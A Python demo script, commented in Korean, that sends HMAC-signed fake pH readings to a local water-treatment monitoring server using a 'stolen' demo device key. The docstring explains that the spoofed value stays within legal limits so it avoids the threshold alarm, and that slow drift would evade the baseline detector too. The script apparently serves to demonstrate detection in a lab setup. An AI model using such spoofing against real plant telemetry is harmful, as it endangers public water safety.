#!/usr/bin/env python3
"""데모 공격: 훔친 정수장 장치 키로 '규정 안이지만 이 시설에서는 이상한' 수질 값을 보낸다 (2026-12-17). 이 데모 안에서만 쓴다.

  python demo/attack_plant_spoof.py                 # pH 7.30 을 60초 동안 5초마다 (데모 기본 장치 비밀)
  python demo/attack_plant_spoof.py --ph 7.3 --seconds 60 --url http://127.0.0.1:8090

평소 값: 장치(plant-sim · 펌웨어 PLANT_SOURCE=replay)가 성남정수장의 실제 수질을 30초마다 보낸다 (pH 약 7.65 ~ 8.01).
공격: pH 7.30 은 먹는물 기준(5.8 ~ 8.5) 안이라 기준 경보(PLANT_ALM)는 울리지 않는다. 서명도 맞다(키를 훔쳤으므로).
탐지: 정수장 에뮬레이터의 실제 데이터 모니터(--monitor-real)가 '이 시설의 평소 값'에서 벗어남을 보고(PLANT_BASE)
      → 서버 PLANT_BASELINE_DEVIATION 사건 → 관제 앱 · Grafana '탐지 점수 vs 문턱' · MQTT plant/alerts.
한계: 장치 키를 훔친 사람이 평소 범위 안에서 천천히 바꾸면 이 탐지는 못 잡는다 (plant/real_detect.py 한계 절).
"""
import argparse
import hashlib
import hmac
import json
import os
import time
import urllib.request


def main() -> None:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8090")
    ap.add_argument("--ph", type=float, default=7.30)
    ap.add_argument("--seconds", type=float, default=60)
    ap.add_argument("--every", type=float, default=5)
    a = ap.parse_args()
    secret = os.environ.get("PLANT_SECRET", "sec-plant-sim").encode()      # 데모 기본값 = '훔친' 키 (tunnel.ps1 로 바꿨으면 그 값)
    end = time.time() + a.seconds
    while time.time() < end:
        detail = f"ph={a.ph:.2f} ntu=0.060 cl=0.95"                             # 탁도 · 염소는 평소 값 근처 - pH 만 속인다
        body = json.dumps({"events": [{"t": int(time.time()), "type": "PLANT_TEL", "detail": detail}]}).encode()
        ts, seq = int(time.time()), int(time.time() * 1000)
        sig = hmac.new(secret, f"{ts}\n{seq}\n".encode() + body, hashlib.sha256).hexdigest()
        req = urllib.request.Request(f"{a.url}/api/v1/sites/site-t/events", data=body, method="POST", headers={
            "Authorization": "Bearer tok-plant-sim", "X-Timestamp": str(ts), "X-Seq": str(seq),
            "X-Signature": sig, "Content-Type": "application/json"})
        try:
            print(urllib.request.urlopen(req, timeout=10).status, "위조 보냄:", detail, flush=True)
        except Exception as e:
            print("거부 · 실패:", e, flush=True)
        time.sleep(a.every)


if __name__ == "__main__":
    main()
